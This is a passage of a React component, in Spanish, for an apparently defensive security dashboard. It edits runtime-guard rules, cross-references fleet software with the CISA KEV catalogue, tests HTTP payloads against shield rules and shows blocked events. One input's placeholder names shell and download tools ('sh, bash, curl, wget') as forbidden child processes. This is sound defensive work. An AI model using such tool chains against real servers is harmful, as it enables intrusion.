                  <div className="space-y-2">
                    <label className="block text-xs text-slate-400">Procesos padre protegidos (separados por coma)</label>
                    <input
                      value={editParentsText}
                      onChange={e => setEditParentsText(e.target.value)}
                      placeholder="nginx, apache2, postgres"
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="block text-xs text-slate-400">Procesos hijo prohibidos (separados por coma)</label>
                    <input
                      value={editChildrenText}
                      onChange={e => setEditChildrenText(e.target.value)}
                      placeholder="sh, bash, curl, wget"
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="flex items-center gap-2 text-xs text-slate-300 pt-1">
                      <input
                        type="checkbox"
                        checked={editingRule.runtime_guard?.auto_contain ?? false}
                        onChange={e => setEditingRule({
                          ...editingRule,
                          runtime_guard: {
                            ...(editingRule.runtime_guard || {}),
                            auto_contain: e.target.checked,
                          },
                        })}
                        className="rounded border-slate-600 bg-slate-800 text-emerald-500"
                      />
                      Auto-contención (terminar proceso hijo en modo Enforce)
                    </label>
                  </div>
                )}
                <div className="space-y-2">
                  <label className="block text-xs text-slate-400">Hosts objetivo (IDs separados por coma; vacío = toda la flota)</label>
                  <input
                    value={(editingRule.target_hosts || []).join(', ')}
                    onChange={e => setEditingRule({
                      ...editingRule,
                      target_hosts: e.target.value.split(',').map(s => s.trim()).filter(Boolean),
                    })}
                    className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                  />
                </div>
                <div className="flex justify-end gap-2">
                  <button onClick={() => setEditingRule(null)} className="px-3 py-2 rounded-lg bg-slate-800 text-slate-300 text-sm">Cancelar</button>
                  <button onClick={handleSaveEdit} disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium">
                    Guardar y sincronizar
                  </button>
                </div>
              </div>
            </div>
          )}
        </div>
      )}

      {/* Sub-tab 2: Exposure Radar */}
      {subTab === 'exposure' && (() => {
        const items = exposure?.items ?? [];
        const q = exposureSearch.trim().toLowerCase();
        const counts = {
          all: items.length,
          exposed: items.filter(it => it.status !== 'shielded' && it.status !== 'detect_only').length,
          detect_only: items.filter(it => it.status === 'detect_only').length,
          shielded: items.filter(it => it.status === 'shielded').length,
          kev: items.filter(it => it.source === 'cisa_kev').length,
          ransomware: items.filter(it => it.ransomware_linked).length,
        };
        const filteredExposure = items.filter(it => {
          if (exposureFilter === 'exposed' && (it.status === 'shielded' || it.status === 'detect_only')) return false;
          if (exposureFilter === 'detect_only' && it.status !== 'detect_only') return false;
          if (exposureFilter === 'shielded' && it.status !== 'shielded') return false;
          if (exposureFilter === 'kev' && it.source !== 'cisa_kev') return false;
          if (exposureFilter === 'ransomware' && !it.ransomware_linked) return false;
          if (q) {
            return (
              (it.host_id || '').toLowerCase().includes(q) ||
              (it.hostname || '').toLowerCase().includes(q) ||
              (it.package_name || '').toLowerCase().includes(q) ||
              (it.cve_id || '').toLowerCase().includes(q) ||
              (it.description || '').toLowerCase().includes(q) ||
              (it.shield_rule_name || '').toLowerCase().includes(q)
            );
          }
          return true;
        });

        return (
          <div className="space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <p className="text-sm text-slate-400">
                Cruce automático del inventario de software de la flota y alertas OSV frente al catálogo CISA KEV de CVEs explotados activamente.
              </p>
              <button
                onClick={handleRefreshKEV}
                disabled={loading}
                className="px-3 py-2 rounded-lg bg-sky-600 hover:bg-sky-500 text-white text-sm flex items-center gap-1.5"
              >
                <RefreshCw className={`w-4 h-4 ${loading ? 'animate-spin' : ''}`} />
                Actualizar CISA KEV
              </button>
            </div>

            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex flex-wrap gap-1.5">
                {([
                  { id: 'all', label: 'Todos', count: counts.all },
                  { id: 'exposed', label: 'Expuestos', count: counts.exposed },
                  { id: 'detect_only', label: 'Solo detectar', count: counts.detect_only },
                  { id: 'shielded', label: 'Blindados', count: counts.shielded },
                  { id: 'kev', label: 'CISA KEV', count: counts.kev },
                  { id: 'ransomware', label: 'Ransomware', count: counts.ransomware },
                ] as const).map(f => (
                  <button
                    key={f.id}
                    onClick={() => setExposureFilter(f.id)}
                    className={`px-2.5 py-1 rounded-full text-xs border transition-colors flex items-center gap-1.5 ${
                      exposureFilter === f.id
                        ? 'bg-amber-500/20 text-amber-200 border-amber-500/50'
                        : 'bg-slate-900 text-slate-400 border-slate-700 hover:text-white'
                    }`}
                  >
                    <span>{f.label}</span>
                    <span className="font-mono text-[10px] opacity-80">{f.count}</span>
                  </button>
                ))}
              </div>
              <div className="relative min-w-[240px]">
                <Search className="w-3.5 h-3.5 text-slate-500 absolute left-3 top-1/2 -translate-y-1/2" />
                <input
                  value={exposureSearch}
                  onChange={e => setExposureSearch(e.target.value)}
                  placeholder="Buscar host, paquete o CVE..."
                  className="w-full bg-slate-900 border border-slate-700 rounded-lg pl-8 pr-3 py-1.5 text-xs text-white placeholder-slate-500"
                />
              </div>
            </div>

            {!exposure || filteredExposure.length === 0 ? (
              <div className="bg-slate-900 border border-slate-700 rounded-xl p-8 text-center text-slate-400">
                <CheckCircle2 className="w-10 h-10 text-emerald-500 mx-auto mb-2" />
                {!exposure || items.length === 0
                  ? 'Sin exposiciones detectadas todavía. Ejecuta un inventario de software en tus agentes para correlacionar CVEs y servicios.'
                  : 'Ninguna exposición coincide con los filtros actuales.'}
              </div>
            ) : (
              <div className="overflow-x-auto bg-slate-900 border border-slate-700 rounded-xl">
                <table className="w-full text-sm">
                  <thead className="bg-slate-800/70 text-slate-300 text-xs uppercase">
                    <tr>
                      <th className="p-3 w-8"></th>
                      <th className="p-3 text-left">Host</th>
                      <th className="p-3 text-left">Servicio / Paquete</th>
                      <th className="p-3 text-left">CVE / Origen</th>
                      <th className="p-3 text-left">Estado</th>
                      <th className="p-3 text-right">Acción</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-800">
                    {filteredExposure.map((it, idx) => {
                      const rowKey = `${it.host_id}-${it.package_name}-${it.cve_id || ''}-${idx}`;
                      const isExpanded = selectedExposureKey === rowKey;
                      return (
                        <React.Fragment key={rowKey}>
                          <tr
                            onClick={() => setSelectedExposureKey(isExpanded ? null : rowKey)}
                            className="hover:bg-slate-800/40 cursor-pointer"
                          >
                            <td className="p-3 text-slate-500">
                              {isExpanded ? <ChevronDown className="w-4 h-4" /> : <ChevronRight className="w-4 h-4" />}
                            </td>
                            <td className="p-3 font-mono text-xs text-slate-200">{it.hostname || it.host_id}</td>
                            <td className="p-3 text-white">{it.package_name} <span className="text-slate-500 text-xs">{it.package_version}</span></td>
                            <td className="p-3">
                              <span className="font-mono text-xs text-emerald-300">{it.cve_id || '-'}</span>
                              {it.source === 'cisa_kev' && (
                                <span className="ml-2 px-1.5 py-0.5 text-[10px] rounded bg-sky-500/20 text-sky-300 border border-sky-500/40">KEV</span>
                              )}
                              {it.ransomware_linked && (
                                <span className="ml-2 px-1.5 py-0.5 text-[10px] rounded bg-red-500/20 text-red-300 border border-red-500/40">RANSOMWARE</span>
                              )}
                            </td>
                            <td className="p-3">
                              {it.status === 'shielded' ? (
                                <span className="px-2 py-0.5 text-xs rounded bg-emerald-500/20 text-emerald-300 border border-emerald-500/40">BLINDADO</span>
                              ) : it.status === 'detect_only' ? (
                                <span className="px-2 py-0.5 text-xs rounded bg-amber-500/20 text-amber-300 border border-amber-500/40">SOLO DETECTAR</span>
                              ) : (
                                <span className="px-2 py-0.5 text-xs rounded bg-red-500/20 text-red-300 border border-red-500/40">EXPUESTO</span>
                              )}
                            </td>
                            <td className="p-3 text-right space-x-1.5 whitespace-nowrap" onClick={e => e.stopPropagation()}>
                              {it.status !== 'shielded' && it.recommended_rule_id && (
                                <button
                                  onClick={() => handleApplyRecommended(it.recommended_rule_id!)}
                                  className="px-2.5 py-1 rounded bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium"
                                >
                                  Aplicar Escudo
                                </button>
                              )}
                              {it.status !== 'shielded' && !it.recommended_rule_id && (
                                <button
                                  onClick={() => handleAutoShieldHost(it.host_id)}
                                  disabled={loading}
                                  className="px-2.5 py-1 rounded bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium"
                                >
                                  Blindar Host
                                </button>
                              )}
                            </td>
                          </tr>
                          {isExpanded && (
                            <tr className="bg-slate-950/60">
                              <td colSpan={6} className="p-4 text-xs space-y-2">
                                <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
                                  <div><span className="text-slate-500">Host ID:</span> <span className="font-mono text-slate-200">{it.host_id}</span></div>
                                  <div><span className="text-slate-500">Sistema Operativo:</span> <span className="text-slate-200">{it.os || '-'}</span></div>
                                  <div><span className="text-slate-500">Origen:</span> <span className="font-mono text-sky-300">{it.source}</span></div>
                                  <div><span className="text-slate-500">Severidad:</span> <span className="uppercase text-amber-300">{it.severity || '-'}</span></div>
                                </div>
                                {(it.shield_rule_name || it.recommended_rule_id) && (
                                  <div className="grid grid-cols-1 md:grid-cols-2 gap-3 pt-1">
                                    {it.shield_rule_name && (
                                      <div><span className="text-slate-500">Escudo que lo cubre:</span> <span className="text-emerald-300">{it.shield_rule_name}</span></div>
                                    )}
                                    {it.recommended_rule_id && (
                                      <div><span className="text-slate-500">Regla recomendada:</span> <span className="font-mono text-slate-300">{it.recommended_rule_id}</span></div>
                                    )}
                                  </div>
                                )}
                                {it.description && (
                                  <div className="pt-2 border-t border-slate-800 text-slate-300 whitespace-pre-wrap break-words leading-relaxed">
                                    {it.description}
                                  </div>
                                )}
                              </td>
                            </tr>
                          )}
                        </React.Fragment>
                      );
                    })}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        );
      })()}

      {/* Sub-tab 3: CISA KEV Catalog */}
      {subTab === 'kev' && (() => {
        const fleetMatchesByCVE = new Map<string, string[]>();
        for (const it of exposure?.items ?? []) {
          if (it.cve_id) {
            const key = it.cve_id.toUpperCase();
            const list = fleetMatchesByCVE.get(key) ?? [];
            const label = it.hostname || it.host_id;
            if (!list.includes(label)) list.push(label);
            fleetMatchesByCVE.set(key, list);
          }
        }
        const totalPages = Math.max(1, Math.ceil(kevTotal / KEV_PAGE_SIZE));
        const currentPage = Math.floor(kevOffset / KEV_PAGE_SIZE) + 1;

        return (
          <div className="space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div>
                <p className="text-sm text-slate-300 font-medium">
                  Catálogo CISA KEV ({status?.kev_count ?? exposure?.kev_count ?? kevTotal} vulnerabilidades explotadas activamente)
                </p>
                <p className="text-xs text-slate-500">
                  {status?.kev_last_refresh
                    ? `Última actualización: ${new Date(status.kev_last_refresh * 1000).toLocaleString()}`
                    : 'Usando catálogo base local'}
                  {exposure?.kev_matches ? ` · ${exposure.kev_matches} coincidencias detectadas en tu flota` : ''}
                </p>
              </div>
              <button
                onClick={handleRefreshKEV}
                disabled={loading || kevLoading}
                className="px-3 py-2 rounded-lg bg-sky-600 hover:bg-sky-500 text-white text-sm flex items-center gap-1.5"
              >
                <RefreshCw className={`w-4 h-4 ${loading || kevLoading ? 'animate-spin' : ''}`} />
                Actualizar CISA KEV
              </button>
            </div>

            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="relative flex-1 min-w-[240px] max-w-md">
                <Search className="w-3.5 h-3.5 text-slate-500 absolute left-3 top-1/2 -translate-y-1/2" />
                <input
                  value={kevQuery}
                  onChange={e => {
                    setKevQuery(e.target.value);
                    setKevOffset(0);
                  }}
                  placeholder="Buscar CVE, fabricante, producto o descripción..."
                  className="w-full bg-slate-900 border border-slate-700 rounded-lg pl-8 pr-3 py-2 text-xs text-white placeholder-slate-500"
                />
              </div>
              <div className="flex items-center gap-2">
                <button
                  onClick={() => {
                    setKevRansomwareOnly(v => !v);
                    setKevOffset(0);
                  }}
                  className={`px-3 py-1.5 rounded-lg text-xs border transition-colors ${
                    kevRansomwareOnly
                      ? 'bg-red-500/20 text-red-200 border-red-500/50'
                      : 'bg-slate-900 text-slate-400 border-slate-700 hover:text-white'
                  }`}
                >
                  Solo vinculadas a Ransomware
                </button>
                <span className="text-xs text-slate-400 font-mono">
                  {kevTotal} resultado(s)
                </span>
              </div>
            </div>

            {kevLoading && kevEntries.length === 0 ? (
              <div className="bg-slate-900 border border-slate-700 rounded-xl p-8 text-center text-slate-400 text-sm">
                Cargando catálogo CISA KEV...
              </div>
            ) : kevEntries.length === 0 ? (
              <div className="bg-slate-900 border border-slate-700 rounded-xl p-8 text-center text-slate-400 text-sm">
                No se encontraron entradas en el catálogo CISA KEV con ese filtro.
              </div>
            ) : (
              <div className="overflow-x-auto bg-slate-900 border border-slate-700 rounded-xl">
                <table className="w-full text-sm">
                  <thead className="bg-slate-800/70 text-slate-300 text-xs uppercase">
                    <tr>
                      <th className="p-3 w-8"></th>
                      <th className="p-3 text-left">CVE ID</th>
                      <th className="p-3 text-left">Fabricante / Producto</th>
                      <th className="p-3 text-left">Vulnerabilidad</th>
                      <th className="p-3 text-left">Añadido</th>
                      <th className="p-3 text-left">Ransomware / Flota</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-800">
                    {kevEntries.map(entry => {
                      const isExpanded = selectedKevId === entry.cveID;
                      const isRansomware = (entry.knownRansomwareCampaignUse || '').toLowerCase() === 'known';
                      const matchedHosts = fleetMatchesByCVE.get(entry.cveID.toUpperCase()) ?? [];
                      return (
                        <React.Fragment key={entry.cveID}>
                          <tr
                            onClick={() => setSelectedKevId(isExpanded ? null : entry.cveID)}
                            className="hover:bg-slate-800/40 cursor-pointer"
                          >
                            <td className="p-3 text-slate-500">
                              {isExpanded ? <ChevronDown className="w-4 h-4" /> : <ChevronRight className="w-4 h-4" />}
                            </td>
                            <td className="p-3 font-mono text-xs text-sky-300 whitespace-nowrap">{entry.cveID}</td>
                            <td className="p-3 text-xs">
                              <div className="text-white font-medium">{entry.vendorProject}</div>
                              <div className="text-slate-400">{entry.product}</div>
                            </td>
                            <td className="p-3 text-xs text-slate-200 max-w-md">{entry.vulnerabilityName}</td>
                            <td className="p-3 text-xs font-mono text-slate-400 whitespace-nowrap">{entry.dateAdded || '-'}</td>
                            <td className="p-3 whitespace-nowrap space-x-1.5">
                              {isRansomware && (
                                <span className="px-1.5 py-0.5 text-[10px] rounded bg-red-500/20 text-red-300 border border-red-500/40">
                                  RANSOMWARE
                                </span>
                              )}
                              {matchedHosts.length > 0 && (
                                <span className="px-1.5 py-0.5 text-[10px] rounded bg-amber-500/20 text-amber-300 border border-amber-500/40">
                                  {matchedHosts.length} host(s)
                                </span>
                              )}
                            </td>
                          </tr>
                          {isExpanded && (
                            <tr className="bg-slate-950/60">
                              <td colSpan={6} className="p-4 text-xs space-y-2.5">
                                <div>
                                  <div className="text-slate-500 uppercase text-[10px] mb-1">Descripción</div>
                                  <p className="text-slate-200 whitespace-pre-wrap break-words leading-relaxed">
                                    {entry.shortDescription || 'Sin descripción disponible.'}
                                  </p>
                                </div>
                                {entry.requiredAction && (
                                  <div>
                                    <div className="text-slate-500 uppercase text-[10px] mb-1">Acción recomendada por CISA</div>
                                    <p className="text-emerald-300 whitespace-pre-wrap break-words leading-relaxed">
                                      {entry.requiredAction}
                                    </p>
                                  </div>
                                )}
                                {matchedHosts.length > 0 && (
                                  <div className="pt-2 border-t border-slate-800">
                                    <div className="text-amber-400 font-medium mb-1">Coincidencias detectadas en tu flota:</div>
                                    <div className="flex flex-wrap gap-1.5">
                                      {matchedHosts.map(h => (
                                        <span key={h} className="px-2 py-0.5 rounded bg-amber-950/50 border border-amber-700/50 font-mono text-[11px] text-amber-200">
                                          {h}
                                        </span>
                                      ))}
                                    </div>
                                  </div>
                                )}
                              </td>
                            </tr>
                          )}
                        </React.Fragment>
                      );
                    })}
                  </tbody>
                </table>
              </div>
            )}

            {kevTotal > KEV_PAGE_SIZE && (
              <div className="flex items-center justify-between text-xs text-slate-400">
                <span>
                  Mostrando {kevOffset + 1} - {Math.min(kevOffset + kevEntries.length, kevTotal)} de {kevTotal}
                </span>
                <div className="flex items-center gap-2">
                  <button
                    disabled={kevOffset === 0 || kevLoading}
                    onClick={() => setKevOffset(Math.max(0, kevOffset - KEV_PAGE_SIZE))}
                    className="px-2.5 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 disabled:opacity-40 flex items-center gap-1"
                  >
                    <ChevronLeft className="w-3.5 h-3.5" /> Anterior
                  </button>
                  <span className="font-mono">
                    {currentPage} / {totalPages}
                  </span>
                  <button
                    disabled={kevOffset + KEV_PAGE_SIZE >= kevTotal || kevLoading}
                    onClick={() => setKevOffset(kevOffset + KEV_PAGE_SIZE)}
                    className="px-2.5 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 disabled:opacity-40 flex items-center gap-1"
                  >
                    Siguiente <ChevronRight className="w-3.5 h-3.5" />
                  </button>
                </div>
              </div>
            )}
          </div>
        );
      })()}

      {/* Sub-tab 3: Exploit Simulator */}
      {subTab === 'simulator' && (
        <div className="space-y-4">
          <div className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-3">
            <h3 className="text-sm font-semibold text-white">Pruebas rápidas de exploits reales (1 clic)</h3>
            <div className="flex flex-wrap gap-2">
              {EXPLOIT_PRESETS.map(p => (
                <button
                  key={p.label}
                  onClick={() => runSimulation(p)}
                  className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-600 text-xs text-emerald-300 flex items-center gap-1.5"
                >
                  <Play className="w-3 h-3" /> {p.label}
                </button>
              ))}
            </div>
          </div>

          <div className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-3">
            <h3 className="text-sm font-semibold text-white">Prueba personalizada de payload HTTP</h3>
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <select value={simRuleId} onChange={e => setSimRuleId(e.target.value)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
                <option value="">Evaluar contra TODOS los escudos HTTP</option>
                {rules.filter(r => r.http_shield).map(r => (
                  <option key={r.id} value={r.id}>{r.name}</option>
                ))}
              </select>
              <select value={simMethod} onChange={e => setSimMethod(e.target.value)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
                <option value="GET">GET</option>
                <option value="POST">POST</option>
                <option value="PUT">PUT</option>
              </select>
              <input value={simURI} onChange={e => setSimURI(e.target.value)} placeholder="URI (/api/login)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={simQuery} onChange={e => setSimQuery(e.target.value)} placeholder="Query string" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={simUA} onChange={e => setSimUA(e.target.value)} placeholder="Header User-Agent" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
            <textarea value={simBody} onChange={e => setSimBody(e.target.value)} rows={2} placeholder="Body HTTP opcional" className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white font-mono" />
            <button onClick={() => runSimulation()} disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium flex items-center gap-1.5">
              <Play className="w-4 h-4" /> Evaluar Payload
            </button>

            {simResult && (
              <div className={`p-4 rounded-xl border ${simResult.matched ? 'bg-red-950/40 border-red-600/50' : 'bg-emerald-950/30 border-emerald-600/40'}`}>
                <div className="flex items-center gap-2 font-semibold text-sm">
                  {simResult.matched ? (
                    <><ShieldAlert className="w-5 h-5 text-red-400" /> <span className="text-red-300">EXPLOIT DETECTADO / BLOQUEABLE ({simResult.matches?.length || 0} coincidencia(s))</span></>
                  ) : (
                    <><CheckCircle2 className="w-5 h-5 text-emerald-400" /> <span className="text-emerald-300">Petición limpia (ningún escudo activado)</span></>
                  )}
                </div>
                {simResult.matches && simResult.matches.map((m, i) => (
                  <div key={i} className="mt-2 p-2.5 rounded bg-slate-900/70 text-xs space-y-1">
                    <div className="text-white font-medium">{m.rule_name} <span className="text-emerald-300 font-mono">[{m.cve_id}]</span></div>
                    <div className="text-slate-400">Patrón: {m.pattern_name} ({m.pattern_id}) · Modo: {m.mode}</div>
                    <div className="font-mono text-amber-300 break-all">Fragmento: {m.snippet}</div>
                  </div>
                ))}
              </div>
            )}
          </div>
        </div>
      )}

      {/* Sub-tab 4: Live Events & EU/ES Threat Matrix */}
      {subTab === 'events' && (() => {
        const q = eventSearch.trim().toLowerCase();
        const blockedCount = events.filter(ev => isBlockedEvent(ev.action_taken)).length;
        const detectedCount = events.length - blockedCount;
        const filteredEvents = events.filter(ev => {
          if (eventFilter === 'blocked' && !isBlockedEvent(ev.action_taken)) return false;
          if (eventFilter === 'detected' && isBlockedEvent(ev.action_taken)) return false;
          if (q) {
            return (
              (ev.host_id || '').toLowerCase().includes(q) ||
              (ev.cve_id || '').toLowerCase().includes(q) ||
              (ev.rule_id || '').toLowerCase().includes(q) ||
              (ev.rule_name || '').toLowerCase().includes(q) ||
              (ev.client_ip || '').toLowerCase().includes(q) ||
              (ev.path || '').toLowerCase().includes(q) ||
              (ev.process_name || '').toLowerCase().includes(q) ||
              (ev.matched_snippet || '').toLowerCase().includes(q)
            );
          }
          return true;
        });

        return (
          <div className="space-y-6">
            <div ref={eventsTableRef} className="bg-slate-900 border border-slate-700 rounded-xl overflow-hidden">
              <div className="px-4 py-3 border-b border-slate-700 flex flex-wrap items-center justify-between gap-3">
                <div className="text-sm font-semibold text-white">
                  Registros del Escudo Virtual ({filteredEvents.length} / {events.length})
                </div>
                <div className="flex flex-wrap items-center gap-2">
                  {([
                    { id: 'all', label: 'Todos', count: events.length },
                    { id: 'blocked', label: 'Bloqueados', count: blockedCount },
                    { id: 'detected', label: 'Solo detectados', count: detectedCount },
                  ] as const).map(f => (
                    <button
                      key={f.id}
                      onClick={() => setEventFilter(f.id)}
                      className={`px-2.5 py-1 rounded-full text-xs border transition-colors flex items-center gap-1.5 ${
                        eventFilter === f.id
                          ? 'bg-rose-500/20 text-rose-200 border-rose-500/50'
                          : 'bg-slate-800 text-slate-400 border-slate-700 hover:text-white'
                      }`}
                    >
                      <span>{f.label}</span>
                      <span className="font-mono text-[10px] opacity-80">{f.count}</span>
                    </button>
                  ))}
                  <div className="relative min-w-[210px]">
                    <Search className="w-3.5 h-3.5 text-slate-500 absolute left-3 top-1/2 -translate-y-1/2" />
                    <input
                      value={eventSearch}
                      onChange={e => setEventSearch(e.target.value)}
                      placeholder="Buscar host, CVE, IP, ruta..."
                      className="w-full bg-slate-800 border border-slate-700 rounded-lg pl-8 pr-3 py-1 text-xs text-white placeholder-slate-500"
                    />
                  </div>
                </div>
              </div>
              {filteredEvents.length === 0 ? (
                <div className="p-6 text-center text-slate-400 text-sm">
                  {events.length === 0
                    ? 'Sin eventos de bloqueo o detección todavía.'
                    : 'No hay eventos que coincidan con el filtro seleccionado.'}
                </div>
              ) : (
                <div className="overflow-x-auto">
                  <table className="w-full text-xs">
                    <thead className="bg-slate-800/70 text-slate-300 uppercase">
                      <tr>
                        <th className="p-2.5 w-8"></th>
                        <th className="p-2.5 text-left">Fecha</th>
                        <th className="p-2.5 text-left">Host</th>
                        <th className="p-2.5 text-left">CVE / Regla</th>
                        <th className="p-2.5 text-left">Acción</th>
                        <th className="p-2.5 text-left">Origen / Ruta / Proceso</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-slate-800">
                      {filteredEvents.map(ev => {
                        const isExpanded = selectedEventId === ev.id;
                        const blocked = isBlockedEvent(ev.action_taken);
                        return (
                          <React.Fragment key={ev.id}>
                            <tr
                              onClick={() => setSelectedEventId(isExpanded ? null : ev.id)}
                              className="hover:bg-slate-800/40 cursor-pointer"
                            >
                              <td className="p-2.5 text-slate-500">
                                {isExpanded ? <ChevronDown className="w-3.5 h-3.5" /> : <ChevronRight className="w-3.5 h-3.5" />}
                              </td>
                              <td className="p-2.5 text-slate-400 whitespace-nowrap">
                                {new Date(ev.timestamp * 1000).toLocaleString()}
                              </td>
                              <td className="p-2.5 font-mono text-slate-200">{ev.host_id}</td>
                              <td className="p-2.5">
                                <div className="text-white font-medium">{ev.rule_name || ev.cve_id || ev.rule_id}</div>
                                {ev.cve_id && <div className="font-mono text-[11px] text-emerald-300">{ev.cve_id}</div>}
                              </td>
                              <td className="p-2.5">
                                <span className={`px-2 py-0.5 rounded border uppercase ${
                                  blocked
                                    ? 'bg-red-500/20 text-red-300 border-red-500/40'
                                    : 'bg-amber-500/20 text-amber-300 border-amber-500/40'
                                }`}>
                                  {ev.action_taken}
                                </span>
                              </td>
                              <td className="p-2.5 font-mono text-slate-300">
                                {[ev.client_ip, ev.method, ev.path, ev.process_name].filter(Boolean).join(' ') || '-'}
                              </td>
                            </tr>
                            {isExpanded && (
                              <tr className="bg-slate-950/60">
                                <td colSpan={6} className="p-4 text-xs space-y-2.5">
                                  <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
                                    <div><span className="text-slate-500">ID Evento:</span> <span className="font-mono text-slate-200 break-all">{ev.id}</span></div>
                                    <div><span className="text-slate-500">Regla:</span> <span className="font-mono text-slate-200">{ev.rule_id}</span></div>
                                    <div><span className="text-slate-500">Capa:</span> <span className="text-sky-300">{ev.layer || '-'}</span></div>
                                    <div><span className="text-slate-500">Severidad:</span> <span className="uppercase text-amber-300">{ev.severity || '-'}</span></div>
                                  </div>
                                  <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
                                    <div><span className="text-slate-500">IP Cliente:</span> <span className="font-mono text-slate-200">{ev.client_ip || '-'}</span></div>
                                    <div><span className="text-slate-500">Método / Ruta:</span> <span className="font-mono text-slate-200">{ev.method || ''} {ev.path || '-'}</span></div>
                                    <div><span className="text-slate-500">Proceso:</span> <span className="font-mono text-slate-200">{ev.process_name || '-'}{ev.pid ? ` (PID ${ev.pid})` : ''}</span></div>
                                    <div><span className="text-slate-500">Patrón ID:</span> <span className="font-mono text-slate-200">{ev.pattern_id || '-'}</span></div>
                                  </div>
                                  {ev.matched_snippet && (
                                    <div className="pt-2 border-t border-slate-800">
                                      <div className="text-slate-500 uppercase text-[10px] mb-1">Fragmento coincidente / Evidencia</div>
                                      <pre className="p-2.5 rounded bg-slate-900 border border-slate-700 font-mono text-amber-300 whitespace-pre-wrap break-all">
                                        {ev.matched_snippet}
                                      </pre>
                                    </div>
                                  )}
                                </td>
                              </tr>
                            )}
                          </React.Fragment>
                        );
                      })}
                    </tbody>
                  </table>
                </div>
              )}
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3">
              {EU_THREAT_MATRIX.map(item => (
                <div key={item.name} className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-1.5">
                  <div className="flex items-center justify-between gap-2">
                    <span className="text-sm font-semibold text-white">{item.name}</span>
                    <AlertTriangle className="w-4 h-4 text-amber-400 shrink-0" />
                  </div>
                  <div className="text-[11px] text-sky-400 font-mono">{item.source}</div>
                  <p className="text-xs text-slate-400">{item.detail}</p>
                  <div className="text-xs text-emerald-300 pt-1 border-t border-slate-800">
                    Mitigación Sentinel: {item.mitigation}
                  </div>
                </div>
              ))}
            </div>
          </div>
        );
      })()}
    </div>
  );
}
